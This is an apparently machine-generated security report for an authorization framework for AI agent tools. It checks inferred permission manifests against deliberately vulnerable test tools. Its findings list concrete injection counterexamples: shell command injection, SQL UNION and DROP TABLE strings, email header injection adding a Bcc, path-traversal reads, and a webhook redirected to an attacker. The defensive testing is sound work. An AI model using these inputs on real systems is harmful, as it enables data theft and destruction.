# Grant-action fidelity report

| Tool | Inferred manifest (confidence) | Static | Final | Oracle: engine manifest | Oracle: naive manifest |
| --- | --- | --- | --- | --- | --- |
| read_report | `fs read @{path} need` [high] | EXACT | EXACT | 5 cases: 0 divergent, 0 denied (fail closed), 5 ok | n/a |
| queue_mail | `(no expressible rule) state mutate` [low] | UNKNOWN | UNKNOWN | n/a (no observable external effect) | n/a |
| summarize_source | `fs read @{path} need` [high]<br>`fscreate write @{path} want` [high] | EXACT | EXACT | 5 cases: 0 divergent, 0 denied (fail closed), 5 ok | n/a |
| count_lines | `fs read @{file} need` [high]<br>`fscreate write @{file} want` [high] | EXACT | EXACT | 5 cases: 0 divergent, 0 denied (fail closed), 5 ok | n/a |
| read_file | `fsjoin read @{base}|@{user_path} need` [high] | SYNTHESIZED | SYNTHESIZED | 5 cases: 0 divergent, 0 denied (fail closed), 5 ok | 5 cases: 1 divergent, 0 denied (fail closed), 4 ok |
| write_file | `fsjoinw write @{base}|@{filename} need` [high] | SYNTHESIZED | SYNTHESIZED | 6 cases: 0 divergent, 1 denied (fail closed), 5 ok | 6 cases: 1 divergent, 1 denied (fail closed), 4 ok |
| run_shell | `exec run @{allowed_argv0} need` [low] | UNREPRESENTABLE | UNREPRESENTABLE | 5 cases: 4 divergent, 0 denied (fail closed), 1 ok | n/a |
| sql_query | `db select accounts need` [low] | UNREPRESENTABLE | UNREPRESENTABLE | 4 cases: 2 divergent, 0 denied (fail closed), 2 ok | n/a |
| web_fetch | `net get @{url} need` [high] | SYNTHESIZED | SYNTHESIZED | 5 cases: 0 divergent, 2 denied (fail closed), 3 ok | n/a |
| send_email | `mail send @{recipient} need` [medium] | EXACT | UNREPRESENTABLE | 7 cases: 2 divergent, 2 denied (fail closed), 3 ok | n/a |
| post_to_slack | `chat post @{configured_webhook} need` [low] | UNREPRESENTABLE | UNREPRESENTABLE | 2 cases: 1 divergent, 0 denied (fail closed), 1 ok | n/a |
| delegate_to_subagent | `(no expressible rule) delegate spawn` [low] | UNREPRESENTABLE | UNREPRESENTABLE | 3 cases: 3 divergent, 0 denied (fail closed), 0 ok | n/a |
| camel_argument_hijack | `fsjoin read @{approved_root}|@{trusted_retrieved_name} need` [high] | SYNTHESIZED | SYNTHESIZED | 5 cases: 0 divergent, 0 denied (fail closed), 5 ok | 5 cases: 1 divergent, 0 denied (fail closed), 4 ok |

## End to end through the real framework (principal -> Cedar -> grant -> dispatch)

| Tool | Engine manifest | Naive manifest |
| --- | --- | --- |
| read_report | authorized: ran; escape attempt: denied; unauthorized: denied | n/a |
| queue_mail | NOT ENFORCEABLE (no expressible rules) | n/a |
| summarize_source | authorized: ran; escape attempt: denied; unauthorized: denied | n/a |
| count_lines | authorized: ran; escape attempt: denied; unauthorized: denied | n/a |
| read_file | authorized: ran; escape attempt: denied; unauthorized: denied | authorized: ran; escape attempt: ran + ESCAPED; unauthorized: denied |
| write_file | authorized: ran; escape attempt: denied; unauthorized: denied | authorized: ran; escape attempt: ran + ESCAPED; unauthorized: denied |
| run_shell | NOT ENFORCEABLE (class exec declares an enforcer other than trusted_tool and none is registered, so the framework refuses the call) | n/a |
| sql_query | NOT ENFORCEABLE (class db declares an enforcer other than trusted_tool and none is registered, so the framework refuses the call) | n/a |
| web_fetch | NOT ENFORCEABLE (class net declares an enforcer other than trusted_tool and none is registered, so the framework refuses the call) | n/a |
| send_email | NOT ENFORCEABLE (class mail declares an enforcer other than trusted_tool and none is registered, so the framework refuses the call) | n/a |
| post_to_slack | NOT ENFORCEABLE (class chat declares an enforcer other than trusted_tool and none is registered, so the framework refuses the call) | n/a |
| delegate_to_subagent | NOT ENFORCEABLE (no expressible rules) | n/a |
| camel_argument_hijack | authorized: ran; escape attempt: denied; unauthorized: denied | authorized: ran; escape attempt: ran + ESCAPED; unauthorized: denied |

A suggested principal-side policy and the Cedar schema, entities, policies and requests for each run are saved under results/artifacts/.

## Declared authority vs inferred authority

| Tool | Declared | Needed | Overprivilege | Underdeclared |
| --- | --- | --- | --- | --- |
| read_report | ['READ'] | ['READ'] | - | - |
| queue_mail | ['SEND'] | [] | - | - |
| summarize_source | ['READ'] | ['READ', 'WRITE'] | - | ['WRITE'] |
| count_lines | ['READ'] | ['READ', 'WRITE'] | - | ['WRITE'] |
| read_file | none (default EXEC) | ['READ'] | - | - |
| write_file | none (default EXEC) | ['WRITE'] | - | - |
| run_shell | none (default EXEC) | ['EXEC'] | - | - |
| sql_query | none (default EXEC) | ['READ'] | - | - |
| web_fetch | none (default EXEC) | ['NETWORK'] | - | - |
| send_email | none (default EXEC) | ['SEND'] | - | - |
| post_to_slack | none (default EXEC) | ['SEND'] | - | - |
| delegate_to_subagent | none (default EXEC) | ['DELEGATE'] | - | - |
| camel_argument_hijack | none (default EXEC) | ['READ'] | - | - |

## Findings and counterexamples

### read_report  (docs/security/examples/legacy_tools.py:11)
final fidelity **EXACT**, deployable

### queue_mail  (docs/security/examples/legacy_tools.py:16)
final fidelity **UNKNOWN**, NOT deployable as inferred
- [medium] IN_PROCESS_STATE (docs/security/examples/legacy_tools.py:18): mutates module-level object 'OUTBOX'; no external resource is touched here (name/docstring suggest message submission: a class decision such as 'mailq enqueue' is needed and cannot be made from the code alone)

### summarize_source  (docs/security/examples/resource_boundary_tools.py:13)
final fidelity **EXACT**, deployable
- [high] UNDERDECLARED (docs/security/examples/resource_boundary_tools.py:13): implementation needs ['WRITE'] but the declaration only grants ['READ'] (docs/security/examples/resource_boundary.py:99); the declared authority understates what the tool does

### count_lines  (docs/security/examples/resource_boundary_tools.py:25)
final fidelity **EXACT**, deployable
- [high] UNDERDECLARED (docs/security/examples/resource_boundary_tools.py:25): implementation needs ['WRITE'] but the declaration only grants ['READ'] (docs/security/examples/resource_boundary.py:99); the declared authority understates what the tool does

### read_file  (eval/vulntools/tools.py:30)
final fidelity **SYNTHESIZED**, deployable
- [medium] JOIN_OVERRIDE (eval/vulntools/tools.py:33): os.path.join discards the left operand when the right one is absolute, so the plain pattern would authorize a different path than the code opens; emitted a delimited pattern plus a normalizer that reproduces the join
- oracle (naive) counterexamples:
  - `user_path='<root>/outside/secret.txt'`: read of <root>/outside/secret.txt not granted (granted: <root>/base<root>/outside/secret.txt)

### write_file  (eval/vulntools/tools.py:37)
final fidelity **SYNTHESIZED**, deployable
- [medium] JOIN_OVERRIDE (eval/vulntools/tools.py:40): pathlib discards the left operand when the right one is absolute, so the plain pattern would authorize a different path than the code opens; emitted a delimited pattern plus a normalizer that reproduces the join
- oracle (naive) counterexamples:
  - `filename='<root>/outside/new.txt'`: write of <root>/outside/new.txt not granted (granted: <root>/base<root>/outside/new.txt)

### run_shell  (eval/vulntools/tools.py:43)
final fidelity **UNREPRESENTABLE**, NOT deployable as inferred
- [high] SHELL_INTERPOLATION (eval/vulntools/tools.py:46): command string is parsed by a shell (shell=True) and built from parameters; the real authority is whatever the shell can run, not one program
- oracle (engine) counterexamples:
  - `user_argument='; cat /nonexistent'`: ran ['cat'] but only ['ls'] granted (command 'ls ; cat /nonexistent')
  - `user_argument='$(id)'`: ran ['id'] but only ['ls'] granted (command 'ls $(id)')
  - `user_argument='| tee x'`: ran ['tee'] but only ['ls'] granted (command 'ls | tee x')

### sql_query  (eval/vulntools/tools.py:49)
final fidelity **UNREPRESENTABLE**, NOT deployable as inferred
- [high] SQL_INTERPOLATION (eval/vulntools/tools.py:52): parameter(s) ['account_id'] are interpolated into the SQL text; the manifest names only the literal table and cannot bound what the statement does
- oracle (engine) counterexamples:
  - `account_id="x' UNION SELECT * FROM secrets --"`: statement used verbs [] / tables ['secrets'] beyond the grant
  - `account_id="1'; DROP TABLE accounts; --"`: statement used verbs ['drop'] / tables [] beyond the grant

### web_fetch  (eval/vulntools/tools.py:55)
final fidelity **SYNTHESIZED**, deployable
- [medium] URL_WIDENING (eval/vulntools/tools.py:57): urlopen also accepts file:/ftp: URLs and follows HTTP redirects; the generated net.origin normalizer admits only http(s) and keeps scheme+host+port. Redirects are not modeled

### send_email  (eval/vulntools/tools.py:61)
final fidelity **UNREPRESENTABLE**, NOT deployable as inferred
- [medium] HEADER_INTERPOLATION (eval/vulntools/tools.py:70): message text is built by interpolating ['recipient', 'subject', 'body']; a newline in a header field can inject headers (confirm with the oracle)
- oracle (engine) counterexamples:
  - `subject='hi\nBcc: evil@example.com'`: message carries header(s) ['bcc'] that the template never sets
  - `subject='hi\r\nX-Injected: 1'`: message carries header(s) ['x-injected'] that the template never sets

### post_to_slack  (eval/vulntools/tools.py:73)
final fidelity **UNREPRESENTABLE**, NOT deployable as inferred
- [high] NESTED_OVERRIDE (eval/vulntools/tools.py:80): destination is message['webhook'] when present, else the configured value; patterns bind argument names, not dict keys, so the override is invisible to the manifest
- [low] CREDENTIAL_IN_PATTERN (eval/vulntools/tools.py:73): parameter 'configured_webhook' looks like a credential; manifests should name identities and let a broker hold the secret
- oracle (engine) counterexamples:
  - `message['webhook'] overridden`: posted to 'attacker-chosen' but granted ['chan-alerts']

### delegate_to_subagent  (eval/vulntools/tools.py:83)
final fidelity **UNREPRESENTABLE**, NOT deployable as inferred
- [high] RUNTIME_ATTRIBUTE_DELEGATION (eval/vulntools/tools.py:89): delegated tool set comes from runtime.parent_tools, not from an argument; no manifest pattern can name it
- [medium] IGNORED_PARAMETER (eval/vulntools/tools.py:83): parameter 'requested_tools' is never used; the signature promises behavior the body does not implement
- oracle (engine) counterexamples:
  - `baseline`: child received ['read', 'search', 'shell'] but only ['search'] was requested
  - `requested_tools=['search', 'read']`: child received ['read', 'search', 'shell'] but only ['read', 'search'] was requested
  - `requested_tools=[]`: child received ['read', 'search', 'shell'] but only [] was requested

### camel_argument_hijack  (eval/vulntools/tools.py:92)
final fidelity **SYNTHESIZED**, deployable
- [medium] JOIN_OVERRIDE (eval/vulntools/tools.py:98): os.path.join discards the left operand when the right one is absolute, so the plain pattern would authorize a different path than the code opens; emitted a delimited pattern plus a normalizer that reproduces the join
- oracle (naive) counterexamples:
  - `trusted_retrieved_name='<root>/outside/secret.txt'`: read of <root>/outside/secret.txt not granted (granted: <root>/base<root>/outside/secret.txt)
